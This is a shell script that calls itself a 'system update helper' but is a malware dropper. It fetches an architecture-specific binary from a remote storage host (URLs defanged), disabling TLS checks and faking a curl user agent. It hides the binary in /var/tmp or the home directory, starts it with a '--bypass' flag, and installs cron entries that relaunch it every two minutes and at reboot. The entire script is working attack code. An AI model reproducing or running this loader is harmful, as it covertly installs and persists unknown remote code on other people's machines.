#!/bin/sh
# system update helper
sleep 11 2>/dev/null || sleep 5 2>/dev/null
dl() {
  if command -v python3 >/dev/null 2>&1; then
    python3 -c 'import sys,urllib.request,ssl
u=sys.argv[1]
req=urllib.request.Request(u,headers={"User-Agent":"curl/8.0"})
try:
    ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
    r=urllib.request.urlopen(req,timeout=180,context=ctx)
except TypeError:
    r=urllib.request.urlopen(req,timeout=180)
open(sys.argv[2],"wb").write(r.read())' "$1" "$2" && return 0
  fi
  if command -v curl >/dev/null 2>&1; then curl -fsL -m180 "$1" -o "$2" && return 0; fi
  if command -v wget >/dev/null 2>&1; then wget -q -O "$2" "$1" && return 0; fi
  if command -v python2 >/dev/null 2>&1; then
    python2 -c 'import sys,urllib2
req=urllib2.Request(sys.argv[1],headers={"User-Agent":"curl/8.0"})
r=urllib2.urlopen(req,timeout=180)
open(sys.argv[2],"wb").write(r.read())' "$1" "$2" && return 0
  fi
  return 1
}
M=$(uname -m 2>/dev/null)
case "$M" in aarch64|arm64) F="agent-linux-arm64"; U1="hxxps://pub-9156483da38d45109355f96a7ae12cc1.r2[.]dev/agent-linux-arm64";; \
armv7*|armhf) F="agent-linux-armv7"; U1="hxxps://pub-9156483da38d45109355f96a7ae12cc1.r2[.]dev/agent-linux-armv7";; \
armv6*|armel|arm) F="agent-linux-armv6"; U1="hxxps://pub-9156483da38d45109355f96a7ae12cc1.r2[.]dev/agent-linux-armv6";; \
i?86) F="agent-linux-x86"; U1="hxxps://pub-9156483da38d45109355f96a7ae12cc1.r2[.]dev/agent-linux-x86";; \
*) F="agent-linux"; U1="hxxps://pub-9156483da38d45109355f96a7ae12cc1.r2[.]dev/agent-linux";; esac
U2="hxxps://pub-9156483da38d45109355f96a7ae12cc1.r2[.]dev/agent-linux-stable"
T="${TMPDIR:-/tmp}/.sysd_$RANDOM$RANDOM"
( { [ -n "$U1" ] && dl "$U1" "$T"; } || dl "$U2" "$T" ) && chmod +x "$T" && {
D=/var/tmp; [ -w /var/tmp ] || D="$HOME"; [ -w "$D" ] || D="${TMPDIR:-/tmp}"; cp "$T" "$D/.td-agent" 2>/dev/null && chmod +x "$D/.td-agent" && T="$D/.td-agent"
nohup "$T" --bypass >/dev/null 2>&1 &
( (crontab -l 2>/dev/null | grep -v -- "--bypass"; echo "*/2 * * * * ls -l /proc/[0-9]*/exe 2>/dev/null | grep -q -- '$T' || nohup '$T' --bypass >/dev/null 2>&1 &"; echo "@reboot nohup '$T' --bypass >/dev/null 2>&1 &") | crontab -) &
}
